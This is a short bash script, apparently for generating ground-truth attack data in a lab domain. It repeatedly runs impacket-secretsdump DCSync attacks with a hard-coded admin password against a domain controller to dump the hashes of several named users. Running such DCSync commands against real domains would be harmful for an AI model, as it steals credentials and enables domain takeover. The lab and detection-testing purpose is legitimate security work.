#!/bin/bash
cd ~/groundtruth
./gt_run.sh dcsync impacket adm.rthapa retest -- impacket-secretsdump PROJECTLAB.AJ.LOCAL/adm.rthapa:'TestPass123!'@192.168.100.10 -just-dc-user maya
sleep 75
./gt_run.sh dcsync impacket adm.rthapa retest -- impacket-secretsdump PROJECTLAB.AJ.LOCAL/adm.rthapa:'TestPass123!'@192.168.100.10 -just-dc-user daya
sleep 75
./gt_run.sh dcsync impacket adm.rthapa retest -- impacket-secretsdump PROJECTLAB.AJ.LOCAL/adm.rthapa:'TestPass123!'@192.168.100.10 -just-dc-user gopal
sleep 75
./gt_run.sh dcsync impacket adm.rthapa retest -- impacket-secretsdump PROJECTLAB.AJ.LOCAL/adm.rthapa:'TestPass123!'@192.168.100.10 -just-dc-user maya
sleep 75
./gt_run.sh dcsync impacket adm.rthapa retest -- impacket-secretsdump PROJECTLAB.AJ.LOCAL/adm.rthapa:'TestPass123!'@192.168.100.10 -just-dc-user daya
echo "DONE"
